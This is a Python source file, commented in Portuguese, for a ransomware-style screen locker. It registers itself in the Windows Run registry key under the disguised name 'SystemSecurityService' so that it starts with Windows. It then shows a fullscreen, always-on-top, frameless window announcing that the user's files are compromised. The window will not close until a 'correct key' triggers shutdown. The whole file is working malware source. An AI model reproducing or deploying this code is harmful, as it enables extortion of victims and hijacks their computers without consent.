import webview
import os
import sys
import winreg

# --- Lógica de Persistência ---

# Nome que aparecerá no registro do Windows
APP_NAME = "SystemSecurityService" 

def get_executable_path():
    """Retorna o caminho do executável se estiver rodando como um bundle PyInstaller."""
    if getattr(sys, 'frozen', False):
        return sys.executable
    return None

def add_to_startup(executable_path):
    """Adiciona o programa à inicialização do Windows (para o usuário atual)."""
    if not executable_path:
        return

    try:
        # Caminho da chave do registro para programas que iniciam com o Windows
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        
        # Abre a chave do registro (HKEY_CURRENT_USER)
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            # Define o valor: nome da aplicação e o caminho para o executável
            winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, f'"{executable_path}"')
            print(f"Adicionado à inicialização: {executable_path}")
    except Exception as e:
        print(f"Erro ao adicionar à inicialização: {e}")

def remove_from_startup():
    """Remove o programa da inicialização do Windows."""
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            # Deleta o valor usando o nome da aplicação
            winreg.DeleteValue(key, APP_NAME)
            print("Removido da inicialização.")
    except FileNotFoundError:
        # O valor não existe, o que é bom.
        print("Não encontrado na inicialização (já estava limpo).")
    except Exception as e:
        print(f"Erro ao remover da inicialização: {e}")

# --- Fim da Lógica de Persistência ---


# Classe da API para expor funções ao JavaScript
class Api:
    def __init__(self):
        self._window = None
        self.allow_close = False # Flag para permitir o fechamento

    def set_window(self, window):
        self._window = window

    def shutdown(self):
        """Permite o fechamento, remove da inicialização e fecha a aplicação."""
        print("Chave correta recebida. Removendo persistência e desligando...")
        remove_from_startup() # <-- PONTO CRÍTICO: REMOVE A PERSISTÊNCIA
        self.allow_close = True
        if self._window:
            self._window.destroy()

# Função para obter o caminho correto dos assets (nosso HTML)
def get_asset_path(path):
    if getattr(sys, 'frozen', False):
        # Estamos rodando em um bundle do PyInstaller
        base_path = sys._MEIPASS
    else:
        # Estamos rodando em um ambiente de desenvolvimento normal
        base_path = os.path.dirname(os.path.abspath(__file__))
    
    return os.path.join(base_path, path)

# Instancia a API aqui para que on_closing possa acessá-la
api = Api()

# Função para evitar que a janela seja fechada
def on_closing():
    # Retornar False impede o fechamento da janela, a menos que a flag allow_close seja True
    if api.allow_close:
        return True
    return False

if __name__ == '__main__':
    # Adiciona à inicialização do Windows se estiver rodando como .exe
    executable_path = get_executable_path()
    if executable_path:
        add_to_startup(executable_path)

    html_file = get_asset_path('ransom_screen.html')

    # Cria a janela webview
    window = webview.create_window(
        'SEUS ARQUIVOS FORAM COMPROMETIDOS',
        html_file,
        js_api=api,
        fullscreen=True,
        on_top=True,
        frameless=True,
        easy_drag=False
    )
    api.set_window(window)

    # Associa o manipulador de fechamento
    window.events.closing += on_closing

    # Inicia a aplicação
    webview.start(debug=False)
    